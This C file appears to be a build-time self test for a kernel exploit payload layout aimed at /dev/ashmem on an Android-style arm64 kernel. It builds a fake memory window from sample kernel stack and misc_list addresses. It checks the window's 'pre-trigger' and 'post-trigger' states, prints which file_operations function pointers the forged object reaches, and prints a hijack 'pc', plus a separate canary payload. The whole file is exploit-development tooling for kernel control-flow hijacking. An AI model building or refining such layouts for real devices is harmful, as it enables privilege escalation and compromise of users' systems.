/* x27_layout_check.c — host-side build-time self test of g3_layout_x27.h */
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include "g3_layout_x27.h"

static const struct { const char *nm; unsigned off; } fops_list[] = {
    { "owner", G3_FOPS_OWNER }, { "llseek", G3_FOPS_LLSEEK },
    { "read", G3_FOPS_READ }, { "write", G3_FOPS_WRITE },
    { "read_iter", G3_FOPS_READ_ITER }, { "write_iter", G3_FOPS_WRITE_ITER },
    { "iterate", G3_FOPS_ITERATE }, { "iterate_shared", G3_FOPS_ITERATE_SH },
    { "poll", G3_FOPS_POLL }, { "unlocked_ioctl", G3_FOPS_UNLOCKED_IOCTL },
    { "compat_ioctl", G3_FOPS_COMPAT_IOCTL }, { "mmap", G3_FOPS_MMAP },
    { "open", G3_FOPS_OPEN }, { "flush", G3_FOPS_FLUSH },
    { "release", G3_FOPS_RELEASE }, { "fsync", G3_FOPS_FSYNC },
    { "fasync", G3_FOPS_FASYNC }, { "lock", G3_FOPS_LOCK },
    { "sendpage", G3_FOPS_SENDPAGE }, { "get_unmapped_area", G3_FOPS_GET_UNMAPPED },
    { "check_flags", G3_FOPS_CHECK_FLAGS },
};

int main(void)
{
    struct g3_geo g;
    unsigned char buf[G3_W_SIZE], post[G3_W_SIZE];
    const char *why = "";
    uint64_t base = 0xFFFFFFC010000000ULL;   /* 16KiB aligned sample stack */
    uint64_t misc_list = 0xFFFFFF800A10DAF8ULL;
    size_t i;

    memset(buf, 0, sizeof(buf));
    g3_geo_from_base(&g, base, misc_list, 57);   /* 57 = /dev/ashmem (10:57) */
    if ((g.W & 0x3FFF) != G3_W_INPAGE) { printf("FAIL: W in-page %#llx\n", (unsigned long long)(g.W & 0x3FFF)); return 1; }
    g3_build(&g, buf);
    if (g3_verify(&g, buf, &why) != 0) { printf("FAIL: pre-trigger: %s\n", why); return 1; }
    if (g3_verify_post(&g, buf, &why) != 0) { printf("FAIL: post-trigger: %s\n", why); return 1; }

    printf("PASS: X27 G3 layout B (T=W+0x40)\n");
    printf("  E=%#llx W=%#llx (in-page %#llx) waiter=%#llx F=%#llx T=%#llx R=%#llx pc=%#llx\n",
           (unsigned long long)g.E, (unsigned long long)g.W, (unsigned long long)(g.W & 0x3FFF),
           (unsigned long long)g.waiter, (unsigned long long)g.F, (unsigned long long)g.T,
           (unsigned long long)g.R, (unsigned long long)g.pc);
    memcpy(post, buf, sizeof(post));
    g3_apply_trigger_model(&g, post);
    printf("  post-trigger window: [0x08]=waiter [0x10]=waiter [0x80]=%#llx [0x88]=%#llx [0x90]=%#llx [0xC0]=%u\n",
           (unsigned long long)g3_ld64(post + 0x80), (unsigned long long)g3_ld64(post + 0x88),
           (unsigned long long)g3_ld64(post + 0x90), g3_ld32(post + 0xC0));
    printf("  fops (post-trigger):");
    for (i = 0; i < sizeof(fops_list) / sizeof(fops_list[0]); i++)
        printf(" %s=%s", fops_list[i].nm, g3_reach(post, (int)fops_list[i].off));
    printf("\n");
    printf("  family1_lo16=%#x family2_lo16=%#x (pre-trigger, must != 2)\n",
           g3_ld32(buf + 0x08) & 0xFFFF, g3_ld32(buf + 0x88) & 0xFFFF);

    /* S1 canary payload (shared with src/x27_canary.c via g3_layout_x27.h) */
    {
        unsigned char cb[G3_W_SIZE];
        memset(cb, 0, sizeof(cb));
        g3_build_canary(cb);
        if (g3_canary_check(cb, &why) != 0) { printf("FAIL: canary %s\n", why); return 1; }
        printf("PASS: X27 S1 canary payload: family1_lo16=%#x family2_lo16=%#x, all qwords 0xAAAA-prefixed (no kernel ptrs)\n",
               g3_ld32(cb + 0x08) & 0xFFFF, g3_ld32(cb + 0x88) & 0xFFFF);
    }
    return 0;
}
